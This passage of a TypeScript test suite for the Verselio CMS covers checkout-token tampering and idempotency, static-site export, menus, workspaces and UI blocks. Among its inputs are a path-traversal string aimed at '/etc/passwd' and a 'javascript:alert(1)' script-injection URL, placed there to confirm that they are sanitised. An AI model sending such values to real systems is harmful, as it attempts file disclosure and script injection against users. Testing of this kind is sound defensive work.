    assert.equal(decShopify.pqSealed, true);

    // Live HTTP server checkout token, tamper rejection, PQ seal, and idempotency deduplication
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const base = srv.url;
    const product = cms.getState().products.find((p) => p.active && p.stock >= 2);
    assert.ok(product, 'Need an active seeded product with stock >= 2');
    const stockBefore = product.stock;

    // Issue checkout token
    const tokRes = await fetch(`${base}/api/store/checkout-token`, { method: 'POST' });
    assert.equal(tokRes.status, 200);
    assert.ok((tokRes.headers.get('cache-control') || '').includes('no-store'));
    const { txToken, idempotencyKey } = (await tokRes.json()) as { txToken: string; idempotencyKey: string };
    assert.ok(txToken && txToken.includes('.'));
    assert.ok(idempotencyKey && idempotencyKey.length >= 12);

    // Tampered txToken must be rejected with 403
    const badRes = await fetch(`${base}/api/store/checkout`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        source: 'public-store',
        gatewayId: 'stripe',
        txToken: `${txToken}tampered`,
        idempotencyKey,
        customerName: 'Claire Laurent',
        customerEmail: 'claire@example.com',
        shippingAddress: '10 Rue de Rivoli',
        city: 'Paris',
        postalCode: '75001',
        country: 'France',
        items: [{ productId: product.id, quantity: 1 }],
      }),
    });
    assert.equal(badRes.status, 403, 'Tampered checkout txToken must be rejected with 403');

    // Valid checkout succeeds with PQ transaction seal and Cache-Control: private, no-store
    const checkoutPayload = {
      source: 'public-store',
      gatewayId: 'stripe',
      txToken,
      idempotencyKey,
      customerName: 'Claire Laurent',
      customerEmail: 'claire@example.com',
      shippingAddress: '10 Rue de Rivoli',
      city: 'Paris',
      postalCode: '75001',
      country: 'France',
      paymentMethodLabel: 'Visa •••• 4242',
      items: [{ productId: product.id, quantity: 1 }],
    };
    const okRes = await fetch(`${base}/api/store/checkout`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(checkoutPayload),
    });
    assert.equal(okRes.status, 201);
    assert.ok((okRes.headers.get('cache-control') || '').includes('no-store'));
    const okJson = (await okRes.json()) as {
      ok: boolean;
      order: {
        id: string;
        gateway: string;
        pqTransactionSeal?: {
          algorithm: string;
          gatewaySecretSealed: boolean;
          idempotencyKey?: string;
          signature: string;
          keyFingerprint: string;
        };
      };
      updatedProducts: Array<{ id: string; stock: number }>;
    };
    assert.equal(okJson.ok, true);
    assert.ok(okJson.order.gateway.toLowerCase().includes('stripe'));
    assert.ok(okJson.order.pqTransactionSeal, 'Order must carry a quantum-resistant transaction seal');
    assert.equal(okJson.order.pqTransactionSeal?.algorithm, 'ML-KEM-768+AES-256-GCM');
    assert.equal(okJson.order.pqTransactionSeal?.gatewaySecretSealed, true);
    assert.equal(okJson.order.pqTransactionSeal?.idempotencyKey, idempotencyKey);
    assert.ok(okJson.order.pqTransactionSeal?.signature && okJson.order.pqTransactionSeal.signature.length >= 32);
    assert.ok(!JSON.stringify(okJson).includes(stripeSec), 'Checkout response must never leak decrypted gateway secret');
    const afterFirstStock = new FlatFileCmsStore(tmpDir).getState().products.find((p) => p.id === product.id)?.stock;
    assert.equal(afterFirstStock, stockBefore - 1, 'Stock must decrement once');

    // Replay with the same idempotencyKey returns the exact same order without decrementing stock a second time
    const replayRes = await fetch(`${base}/api/store/checkout`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(checkoutPayload),
    });
    assert.equal(replayRes.status, 200);
    const replayJson = (await replayRes.json()) as {
      deduplicated?: boolean;
      order: { id: string };
    };
    assert.equal(replayJson.deduplicated, true, 'Replayed idempotencyKey must be deduplicated');
    assert.equal(replayJson.order.id, okJson.order.id, 'Deduplicated replay must return original order ID');
    const reloadedStore = new FlatFileCmsStore(tmpDir);
    const afterReplayStock = reloadedStore.getState().products.find((p) => p.id === product.id)?.stock;
    assert.equal(afterReplayStock, stockBefore - 1, 'Replayed checkout must NOT decrement stock twice');
  } finally {
    if (srv) await srv.close();
    if (prevPass === undefined) delete process.env.VERSELIO_ADMIN_PASSWORD;
    else process.env.VERSELIO_ADMIN_PASSWORD = prevPass;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Post Card enableCardLink toggle disables and re-enables post links across card layouts', async () => {
  const { DEFAULT_POST_CARD_DESIGN } = await import('../src/utils/postCardDesign');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-card-link-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);

    // Disable links on regular vertical layout
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.postCardDesign = {
        ...DEFAULT_POST_CARD_DESIGN,
        layout: 'vertical',
        enableCardLink: false,
      };
    });
    const zipDisabled = await JSZip.loadAsync((await buildStaticSiteZip(cms.getState())).zipBuffer);
    const indexDisabled = (await zipDisabled.file('index.html')?.async('string')) || '';
    const gridDisabled = indexDisabled.slice(indexDisabled.indexOf('vsl-posts-grid'));
    assert.ok(!gridDisabled.includes('href="posts/'), 'Disabled Post Card links must not render <a href="posts/..."> inside cards');

    // Disable links on inset-knockout + flip-card 3D layout
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.postCardDesign = {
        ...DEFAULT_POST_CARD_DESIGN,
        layout: 'inset-knockout',
        animation: 'flip-flop-y',
        enableCardLink: false,
      };
    });
    const zipFlipDisabled = await JSZip.loadAsync((await buildStaticSiteZip(cms.getState())).zipBuffer);
    const indexFlipDisabled = (await zipFlipDisabled.file('index.html')?.async('string')) || '';
    const gridFlipDisabled = indexFlipDisabled.slice(indexFlipDisabled.indexOf('vsl-posts-grid'));
    assert.ok(!gridFlipDisabled.includes('href="posts/'), 'Disabled Post Card links must omit links on flip-card/knockout layout too');

    // Re-enable links
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.postCardDesign = {
        ...DEFAULT_POST_CARD_DESIGN,
        layout: 'vertical',
        enableCardLink: true,
      };
    });
    const zipEnabled = await JSZip.loadAsync((await buildStaticSiteZip(cms.getState())).zipBuffer);
    const indexEnabled = (await zipEnabled.file('index.html')?.async('string')) || '';
    const gridEnabled = indexEnabled.slice(indexEnabled.indexOf('vsl-posts-grid'));
    assert.ok(gridEnabled.includes('href="posts/'), 'Enabled Post Card links must render <a href="posts/..."> inside cards');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Blog Title defaults to "Verselio Studio" and propagates custom title to index.html, RSS, and JSON Feed', async () => {
  const { buildJsonFeed11 } = await import('../src/utils/jsonExport');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-blog-title-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    assert.equal(cms.getState().siteSettings.siteName, 'Verselio Studio', 'Default blog title must be "Verselio Studio"');

    cms.updateState((s) => {
      s.siteSettings.siteName = 'Atelier Nord Journal';
    });
    const state = cms.getState();
    const { zipBuffer } = await buildStaticSiteZip(state);
    const zip = await JSZip.loadAsync(zipBuffer);

    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const rssXml = (await zip.file('rss.xml')?.async('string')) || '';
    const jsonFeed = buildJsonFeed11(state);

    assert.ok(indexHtml.includes('<title>Atelier Nord Journal'), 'index.html <title> must reflect custom Blog Title');
    assert.ok(indexHtml.includes('>Atelier Nord Journal</a>'), 'Header brand must reflect custom Blog Title');
    assert.ok(rssXml.includes('<title>Atelier Nord Journal</title>'), 'RSS feed must reflect custom Blog Title');
    assert.equal(jsonFeed.title, 'Atelier Nord Journal', 'JSON Feed must reflect custom Blog Title');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Disabling Search Feature omits search.html, search-index.json, header search UI, bootstrap JSON, and search runtime JS', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-disable-search-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    assert.equal(cms.getState().siteSettings.searchEnabled, true, 'Search should default to enabled');

    cms.updateState((s) => {
      s.siteSettings.searchEnabled = false;
    });
    const { zipBuffer } = await buildStaticSiteZip(cms.getState());
    const zip = await JSZip.loadAsync(zipBuffer);

    assert.equal(zip.file('search.html'), null, 'search.html must not be generated when Search is disabled');
    assert.equal(zip.file('search-index.json'), null, 'search-index.json must not be generated when Search is disabled');

    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const sitemapXml = (await zip.file('sitemap.xml')?.async('string')) || '';
    const siteFxJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';

    assert.ok(!indexHtml.includes('vsl-search-box'), 'Header must not render search input box when disabled');
    assert.ok(!indexHtml.includes('href="search.html"'), 'Header nav must not render Search link when disabled');
    assert.ok(!indexHtml.includes('vsl-search-bootstrap'), 'HTML must not embed search bootstrap JSON when disabled');
    assert.ok(!indexHtml.includes('search.html?q='), 'Tag chips must render as spans instead of search links when disabled');
    assert.ok(!sitemapXml.includes('search.html'), 'sitemap.xml must not include search.html when disabled');
    assert.ok(!siteFxJs.includes('search-index.json'), 'assets/site-fx.js must omit search runtime when disabled');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Top Menu reordering (Blog & Pages freely movable) and nested Sub-Menus render in order and omit hidden targets', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-top-menu-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const initial = cms.getState();
    const pages = initial.pages.filter((p) => p.status === 'published' && p.slug !== 'index' && !p.is404);
    assert.ok(pages.length >= 2, 'Need at least 2 seeded non-index published pages');

    // Add a 3rd published page that is hidden to verify sub-menu filters out hidden targets
    const now = new Date().toISOString();
    cms.updateState((s) => {
      s.pages.push({
        ...s.pages[0],
        id: 'pg-secret-sub',
        title: 'Hidden Secret Page',
        slug: 'hidden-secret-page',
        excerpt: 'Should never appear',
        contentMarkdown: 'Secret',
        blocks: [{ id: 'b-sec-1', type: 'paragraph', data: { text: 'Secret' } }],
        editorMode: 'blocks',
        status: 'published',
        hidden: true,
        is404: false,
        tags: [],
        monthFolder: '2026-12',
        createdAt: now,
        updatedAt: now,
        revisions: [],
        revisionCounter: 1,
        order: 99,
      });

      const headerMenu = s.menus.find((m) => m.position === 'header');
      assert.ok(headerMenu, 'Seeded header menu must exist');
      headerMenu.items = [
        {
          id: 'mi-about-first',
          label: 'Studio First',
          linkType: 'page',
          target: pages[0].slug,
          openInNewTab: false,
          order: 0,
        },
        {
          id: 'mi-blog-second',
          label: 'Journal',
          linkType: 'blog',
          target: '/index',
          openInNewTab: false,
          order: 1,
          children: [
            {
              id: 'mi-sub-visible',
              label: 'Nested Visible Page',
              linkType: 'page',
              target: pages[1].slug,
              openInNewTab: false,
              order: 0,
            },
            {
              id: 'mi-sub-hidden',
              label: 'Nested Hidden Page',
              linkType: 'page',
              target: 'hidden-secret-page',
              openInNewTab: false,
              order: 1,
            },
            {
              id: 'mi-sub-ext',
              label: 'External Docs',
              linkType: 'custom',
              target: 'https://example.org/docs',
              order: 2,
              openInNewTab: true,
            },
          ],
        },
        {
          id: 'mi-custom-third',
          label: 'Contact Last',
          linkType: 'custom',
          target: '#contact',
          openInNewTab: false,
          order: 2,
        },
      ];
    });

    const { zipBuffer } = await buildStaticSiteZip(cms.getState());
    const zip = await JSZip.loadAsync(zipBuffer);
    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';

    const navStart = indexHtml.indexOf('<nav');
    const navEnd = indexHtml.indexOf('</nav>');
    assert.ok(navStart !== -1 && navEnd !== -1, 'index.html must contain <nav> element');
    const navHtml = indexHtml.slice(navStart, navEnd);

    const idxFirst = navHtml.indexOf('Studio First');
    const idxJournal = navHtml.indexOf('Journal');
    const idxLast = navHtml.indexOf('Contact Last');
    assert.ok(idxFirst !== -1 && idxJournal !== -1 && idxLast !== -1, 'All custom top-level menu items must render');
    assert.ok(idxFirst < idxJournal && idxJournal < idxLast, 'Top menu must preserve exact custom ordering (Page before Blog before Custom)');
    assert.ok(navHtml.includes('href="#contact"'), 'Hash anchor menu item must preserve #contact href');

    // Sub-menu structure rendered (Mega-Menu Morph by default or classic .vsl-nav-submenu), visible child present, hidden child filtered out
    assert.ok(navHtml.includes('vsl-nav-group'), 'Parent menu item with children must render .vsl-nav-group');
    assert.ok(
      navHtml.includes('vsl-mega-stage') || navHtml.includes('vsl-nav-submenu'),
      'Sub-menu presentation must render Mega-Menu Morph stage or classic dropdown'
    );
    assert.ok(navHtml.includes('Nested Visible Page'), 'Visible sub-menu child must render');
    assert.ok(navHtml.includes('External Docs'), 'Custom sub-menu child must render');
    assert.ok(!navHtml.includes('Nested Hidden Page'), 'Hidden page in sub-menu must NOT render');
    assert.ok(!navHtml.includes('hidden-secret-page'), 'Hidden page slug must NOT appear in nav');

    // Page already inside sub-menu should not be duplicated as an extra top-level link
    const occurrences = navHtml.split(`${pages[1].slug}.html`).length - 1;
    assert.equal(occurrences, 1, 'Page included inside a sub-menu must not be duplicated at top level');

    // Stylesheet includes sub-menu CSS
    assert.ok(
      styleCss.includes('.vsl-mega-stage') || styleCss.includes('.vsl-nav-submenu'),
      'Exported stylesheet must include sub-menu CSS'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Multi-CMS WorkspaceManager creates isolated CMS folders, switches workspaces, and blocks path traversal', async () => {
  const { WorkspaceManager, sanitizeWorkspaceSlug } = await import('./workspaces');
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-workspaces-'));
  try {
    const defaultDir = path.join(tmpRoot, 'default-vault');
    const wsRoot = path.join(tmpRoot, 'verselio-workspaces');
    const mgr = new WorkspaceManager(defaultDir, wsRoot);
    const initial = mgr.listWorkspaces();
    assert.ok(initial.workspaces.length >= 1, 'Default CMS workspace must be initialized');

    assert.equal(sanitizeWorkspaceSlug('../../etc/passwd'), 'etc-passwd');
    assert.throws(() => mgr.selectWorkspace('../escape'), /not found|invalid/i);

    const created = mgr.createWorkspace('Nordic Architecture Press', 'nordic-press');
    assert.equal(created.workspace.name, 'Nordic Architecture Press');
    assert.ok(fs.existsSync(path.join(wsRoot, created.workspace.slug)), 'Created CMS must have its own dedicated folder on disk');

    const defaultSel = mgr.selectWorkspace(initial.workspaces[0].id);
    defaultSel.store.updateState((s) => {
      s.siteSettings.siteName = 'Site Alpha';
    });
    created.store.updateState((s) => {
      s.siteSettings.siteName = 'Site Beta';
    });

    assert.equal(defaultSel.store.getState().siteSettings.siteName, 'Site Alpha');
    assert.equal(created.store.getState().siteSettings.siteName, 'Site Beta');
    assert.notEqual(
      defaultSel.workspace.folderName,
      created.workspace.folderName,
      'Each CMS workspace must persist into an isolated folder'
    );
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }
});

test('All 11 new UIArc/motion/media blocks render safe static HTML and tree-shake cleanly in export analyzer', async () => {
  const {
    createDefaultAnnouncementBarConfig,
    createDefaultBubbleAnimationConfig,
    createDefaultCardStackConfig,
    createDefaultCountdownBlockConfig,
    createDefaultExpandableCardConfig,
    createDefaultFloatingButtonsConfig,
    createDefaultIconShowcaseConfig,
    createDefaultImageCompareConfig,
    createDefaultLottieBlockConfig,
    createDefaultMetricCardConfig,
    createDefaultSplitButtonConfig,
  } = await import('../src/utils/uiArcBlocks');
  const { buildUiArcStaticCss, buildUiArcStaticJs } = await import('../src/utils/uiArcExportAssets');
  const { analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');
  const { ICON_CATALOG } = await import('../src/utils/iconLibrary');

  assert.ok(ICON_CATALOG.length >= 60, 'Icon library must expose at least 60 crisp SVG icons');

  // Verify strict tree-shaking when all flags are false
  const emptyFlags = {
    splitButton: false,
    floatingButtons: false,
    expandableCard: false,
    bubbleAnimation: false,
    lottie: false,
    iconShowcase: false,
    announcementBar: false,
    countdown: false,
    metricCard: false,
    imageCompare: false,
    cardStack: false,
    megaMenuMorph: false,
    themeSwitchAnimation: 'none' as const,
    themeSwitchDurationMs: 520,
  };
  assert.equal(buildUiArcStaticCss(emptyFlags).trim(), '', 'Unused UIArc blocks must emit zero CSS');
  assert.equal(buildUiArcStaticJs(emptyFlags).trim(), '', 'Unused UIArc blocks must emit zero JS');

  const html = renderBlocksToStaticHtml([
    { id: 'b1', type: 'split_button', data: { splitButton: createDefaultSplitButtonConfig() } },
    { id: 'b2', type: 'floating_buttons', data: { floatingButtons: createDefaultFloatingButtonsConfig() } },
    { id: 'b3', type: 'expandable_card', data: { expandableCard: createDefaultExpandableCardConfig() } },
    { id: 'b4', type: 'bubble_animation', data: { bubbleAnimation: createDefaultBubbleAnimationConfig() } },
    { id: 'b5', type: 'lottie', data: { lottieBlock: createDefaultLottieBlockConfig() } },
    { id: 'b6', type: 'icon_showcase', data: { iconShowcase: createDefaultIconShowcaseConfig() } },
    { id: 'b7', type: 'announcement_bar', data: { announcementBar: createDefaultAnnouncementBarConfig() } },
    { id: 'b8', type: 'countdown', data: { countdownBlock: createDefaultCountdownBlockConfig() } },
    { id: 'b9', type: 'metric_card', data: { metricCard: createDefaultMetricCardConfig() } },
    {
      id: 'b10',
      type: 'image_compare',
      data: {
        imageCompare: {
          ...createDefaultImageCompareConfig(),
          beforeUrl: 'assets/media/before.jpg',
          afterUrl: 'assets/media/after.jpg',
        },
      },
    },
    { id: 'b11', type: 'card_stack', data: { cardStack: createDefaultCardStackConfig() } },
  ]);

  assert.ok(html.includes('data-vsl-split-btn="true"'), 'Split-button must render');
  assert.ok(html.includes('data-vsl-fab-group="true"'), 'Floating-buttons group must render');
  assert.ok(html.includes('data-vsl-expandable-cards='), 'Expandable card must render');
  assert.ok(html.includes('data-vsl-bubbles="true"'), 'Bubble animation must render');
  assert.ok(html.includes('data-vsl-lottie="true"'), 'Lottie player must render');
  assert.ok(html.includes('vsl-ics-wrap'), 'Icon showcase block must render');
  assert.ok(html.includes('data-vsl-announcement="true"'), 'Announcement bar must render');
  assert.ok(html.includes('data-vsl-countdown="true"'), 'Countdown block must render');
  assert.ok(html.includes('data-vsl-metric-cards="true"'), 'Metric card block must render');
  assert.ok(html.includes('data-vsl-image-compare="true"'), 'Image compare slider must render');
  assert.ok(html.includes('data-vsl-card-stack="true"'), 'Card stack block must render');

  // Verify exportAnalyzer flags & bundle inclusion
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-uiarc-manifest-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    cms.updateState((s) => {
      s.posts[0].status = 'published';
      s.posts[0].hidden = false;
      s.posts[0].editorMode = 'blocks';
      s.posts[0].blocks.push(
        { id: 'mb1', type: 'split_button', data: { splitButton: createDefaultSplitButtonConfig() } },
        { id: 'mb2', type: 'card_stack', data: { cardStack: createDefaultCardStackConfig() } }
      );
    });
    const manifest = analyzeExportFeatures(cms.getState());
    assert.equal(manifest.hasSplitButton, true);
    assert.equal(manifest.hasCardStack, true);
    assert.equal(manifest.hasLottie, false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('14 UIArc Charts, Metric Ticker sparklines, Animista swirl-in-bottom-bck, and Media Usage Meter compute accurately', async () => {
  const { renderChartBlockToStaticSvg } = await import('../src/utils/content');
  const { buildAnimistaCssRule } = await import('../src/utils/animistaPresets');
  const { computeMediaStorageBreakdown } = await import('../src/utils/mediaUsage');
  const { createDefaultStockTickerConfig } = await import('../src/utils/stockTicker');

  const uiArcChartTypes = [
    'streamgraph',
    'brush',
    'waffle',
    'slope',
    'sparkline',
    'activity_heatmap',
    'ridgeline',
    'treemap',
    'split_bar',
    'sunburst',
    'funnel',
    'line',
    'bar',
    'pie',
  ] as const;

  for (const chartType of uiArcChartTypes) {
    const svg = renderChartBlockToStaticSvg({
      chartType,
      title: `UIArc ${chartType}`,
      labels: ['Jan', 'Feb', 'Mar', 'Apr', 'May'],
      datasets: [
        { id: 's1', label: 'Primary', data: [42, 58, 51, 74, 88], color: '#2563eb' },
        { id: 's2', label: 'Secondary', data: [28, 35, 44, 49, 63], color: '#10b981' },
      ],
      showGrid: true,
      legendPosition: 'top',
      smoothTension: 0.35,
      heightPx: 320,
    });
    assert.ok(svg.includes('<svg') && svg.includes('</svg>'), `Chart type "${chartType}" must render valid SVG`);
  }

  // Metric Ticker mode emits sparkline SVG & metric-ticker class
  const metricTickerHtml = renderBlocksToStaticHtml([
    { id: 'st-1', type: 'stock_ticker', data: { stockTicker: createDefaultStockTickerConfig() } },
  ]);
  assert.ok(metricTickerHtml.includes('is-metric-ticker'), 'Stock ticker must support Metric Ticker display mode');
  assert.ok(metricTickerHtml.includes('vsl-st-spark'), 'Metric Ticker must render inline sparklines');

  // Animista swirl-in-bottom-bck preset CSS
  const aniCss = buildAnimistaCssRule({ presetId: 'swirl-in-bottom-bck', durationMs: 650 });
  assert.ok(aniCss.includes('vsl-ani-swirl-in-bottom-bck'), 'Animista CSS must emit keyframe name');
  assert.ok(aniCss.includes('rotate(540deg)'), 'swirl-in-bottom-bck must rotate 540deg from back');

  // Media Usage Meter breakdown math
  const now = new Date().toISOString();
  const breakdown = computeMediaStorageBreakdown([
    {
      id: 'm1', title: 'Photo', filename: 'a.jpg', url: '/a.jpg', alt: '', caption: '',
      mimeType: 'image/jpeg', kind: 'image', sizeBytes: 500_000, compressedBytes: 500_000,
      category: 'Photos', tags: [], uploadedAt: now,
    },
    {
      id: 'm2', title: 'Track', filename: 'b.mp3', url: '/b.mp3', alt: '', caption: '',
      mimeType: 'audio/mpeg', kind: 'audio', sizeBytes: 300_000, compressedBytes: 300_000,
      category: 'Audio', tags: [], uploadedAt: now,
    },
    {
      id: 'm3', title: 'Clip', filename: 'c.mp4', url: '/c.mp4', alt: '', caption: '',
      mimeType: 'video/mp4', kind: 'video', sizeBytes: 200_000, compressedBytes: 200_000,
      category: 'Video', tags: [], uploadedAt: now,
    },
  ]);
  assert.equal(breakdown.totalBytes, 1_000_000);
  assert.equal(breakdown.totalFiles, 3);
  const imgSeg = breakdown.segments.find((s) => s.id === 'image');
  const audSeg = breakdown.segments.find((s) => s.id === 'audio');
  const vidSeg = breakdown.segments.find((s) => s.id === 'video');
  assert.equal(imgSeg?.bytes, 500_000);
  assert.equal(audSeg?.bytes, 300_000);
  assert.equal(vidSeg?.bytes, 200_000);
  assert.equal(Math.round(imgSeg?.sharePct || 0), 50);
});

test('Static export bundles Theme Switch Animation, Mega-Menu Morph, and Homepage Card Stack Roller', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-uiarc-site-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    cms.updateState((s) => {
      const theme = s.themes.find((t) => t.id === s.cmsSettings.activeThemeId) || s.themes[0];
      theme.themeSwitchAnimation = 'diagonal-sweep';
      theme.themeSwitchDurationMs = 640;
      s.siteSettings.homepagePostDisplay = 'card-stack-roller';
      const headerMenu = s.menus.find((m) => m.position === 'header') || s.menus[0];
      headerMenu.subMenuStyle = 'mega-morph';
      headerMenu.megaMenuConfig = {
        enabled: true,
        surface: 'glass',
        columns: 2,
        panelWidthPx: 540,
        borderRadiusPx: 16,
        morphDurationMs: 240,
        accentColor: '#2563eb',
        showIcons: true,
        showDescriptions: true,
        featuredEnabled: true,
        featuredTitle: 'New Monograph',
        featuredDescription: 'Read our annual design report.',
        featuredCtaLabel: 'Read Now',
        featuredCtaUrl: 'index.html',
      };
      headerMenu.items = [
        {
          id: 'm-parent',
          label: 'Explore',
          linkType: 'blog',
          target: '/index',
          openInNewTab: false,
          order: 0,
          children: [
            {
              id: 'm-child-1',
              label: 'Journal',
              linkType: 'blog',
              target: '/index',
              openInNewTab: false,
              order: 0,
              icon: 'sparkles',
              description: 'Latest design notes',
              badge: 'New',
            },
          ],
        },
      ];
    });

    const { zipBuffer } = await buildStaticSiteZip(cms.getState());
    const zip = await JSZip.loadAsync(zipBuffer);
    const indexHtml = (await zip.file('index.html')?.async('string')) || '';
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';
    const siteFxJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';

    assert.ok(indexHtml.includes('data-vsl-mega-nav="true"'), 'Header must render Mega-Menu Morph navigation');
    assert.ok(indexHtml.includes('vsl-mega-feat'), 'Mega-Menu Morph must render featured spotlight card');
    assert.ok(indexHtml.includes('data-vsl-card-stack="true"'), 'Homepage must render Card Stack Roller when selected');
    assert.ok(indexHtml.includes('data-wheel="1"'), 'Homepage Card Stack Roller must enable mouse-wheel rolling');
    assert.ok(styleCss.includes('vslThemeDiagonalSweep'), 'Stylesheet must include customizable theme switch keyframes');
    assert.ok(styleCss.includes('.vsl-mega-stage'), 'Stylesheet must include Mega-Menu Morph CSS');
    assert.ok(siteFxJs.includes('diagonal-sweep'), 'Runtime JS must include configured theme switch animation');
    assert.ok(siteFxJs.includes('data-vsl-card-stack'), 'Runtime JS must include Card Stack mouse-wheel controller');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('All 47 blocks, workspace media bundling, UIArc/Pin3D runtimes, non-block tree-shaking, and single-HTML export work cleanly', async () => {
  const { exportAsSingleHtml } = await import('./exporter');
  const { analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-47blocks-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const fakeMedia = 'workspace-audit-asset.png';
    const png1x1 = Buffer.from(
      'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=',
      'base64'
    );
    fs.writeFileSync(path.join(cms.dirs.media, fakeMedia), png1x1);
    const mediaUrl = `/api/media/file/${fakeMedia}`;

    const state = cms.getState();
    const allBlockTypes: Array<import('../src/types/cms').ContentBlockType> = [
      'heading', 'paragraph', 'image', 'gallery', 'flex_gallery', 'grid_mosaic', 'timeline', 'visual_timeline',
      'map', 'charts', 'music_player', 'media', 'quote', 'code', 'callout', 'array_list', 'animation',
      'custom_file', 'hr_separator', 'responsive_embed', 'social_embed', 'cta_button', 'share_buttons',
      'qr_code', 'layout_grid', 'resizable_box', 'asset_ticker', 'stock_ticker', 'flickity_slider',
      'infinite_scroll', 'tabs', 'poll', 'background', 'lamp_effect', 'pin_3d', 'disintegrating_gallery',
      'split_button', 'floating_buttons', 'expandable_card', 'bubble_animation', 'lottie', 'icon_showcase',
      'announcement_bar', 'countdown', 'metric_card', 'image_compare', 'card_stack',
    ];
    assert.equal(allBlockTypes.length, 47);

    state.posts[0].editorMode = 'blocks';
    state.posts[0].status = 'published';
    state.posts[0].hidden = false;
    state.posts[0].blocks = allBlockTypes.map((type, idx): import('../src/types/cms').ContentBlock => {
      const id = `blk-full-${idx}`;
      const partialData = (obj: Record<string, unknown>) =>
        obj as unknown as import('../src/types/cms').ContentBlock['data'];
      if (type === 'image') return { id, type, data: { url: mediaUrl, alt: 'Audit Image' } };
      if (type === 'custom_file') return { id, type, data: partialData({ customFile: { name: fakeMedia, url: mediaUrl, sizeLabel: '1 KB', mimeType: 'image/png' } }) };
      if (type === 'media') return { id, type, data: partialData({ mediaType: 'video', url: mediaUrl, caption: 'Clip', poster: mediaUrl }) };
      if (type === 'cta_button') return { id, type, data: partialData({ ctaButton: { label: 'Start', url: 'https://example.com', shadow: 'medium', rainbow: true, ripple: true } }) };
      if (type === 'stock_ticker') return { id, type, data: partialData({ stockTicker: { size: 'normal', symbols: ['AAPL', 'MSFT'] } }) };
      if (type === 'poll') return { id, type, data: partialData({ pollBlock: { pollId: 'poll-safe', question: 'Safe?', backgroundImageUrl: 'javascript:alert(1)', options: [{ id: 'a', label: 'A' }, { id: 'b', label: 'B' }] } }) };
      if (type === 'pin_3d') return { id, type, data: partialData({ pin3d: { title: 'Pin', imageUrl: mediaUrl } }) };
      if (type === 'expandable_card') return { id, type, data: partialData({ expandableCard: { expandMode: 'modal', cards: [{ id: 'ec1', title: 'Card', imageUrl: mediaUrl, body: 'Body' }] } }) };
      if (type === 'lottie') return { id, type, data: partialData({ lottieBlock: { trigger: 'scroll', title: 'Lottie' } }) };
      if (type === 'metric_card') return { id, type, data: partialData({ metricCard: { animateCountUp: true, cards: [{ id: 'm1', label: 'Throughput', value: '99.9%' }] } }) };
      if (type === 'layout_grid') return { id, type, data: partialData({ layoutGrid: { columns: [{ id: 'c1', blocks: [{ id: 'n1', type: 'paragraph', data: { text: 'Nested col' } }] }] } }) };
      if (type === 'resizable_box') return { id, type, data: partialData({ resizableBox: { title: 'Box', blocks: [{ id: 'n2', type: 'callout', data: { text: 'Nested box' } }] } }) };
      if (type === 'tabs') return { id, type, data: partialData({ tabsBlock: { tabs: [{ id: 't1', label: 'Tab 1', blocks: [{ id: 'n3', type: 'paragraph', data: { text: 'Nested tab' } }] }] } }) };
      if (type === 'charts') return { id, type, data: partialData({ chartConfig: { chartType: 'bar', title: 'Bar', labels: ['A'], datasets: [{ label: 'S', data: [5], color: '#2563eb' }] } }) };
      return { id, type, data: {} };
    });

    const outDir = path.join(tmpDir, 'public-build');
    const built = await buildStaticSiteZip(state, outDir, 1);
    const postKey = Object.keys(built.files).find((k) => k.endsWith(`${state.posts[0].slug}.html`))!;
    const postHtml = built.files[postKey];
    const css = built.files['assets/style.css'];
    const js = built.files['assets/site-fx.js'];

    assert.ok(fs.existsSync(path.join(outDir, 'assets', 'media', fakeMedia)), 'Workspace media must be bundled into assets/media');
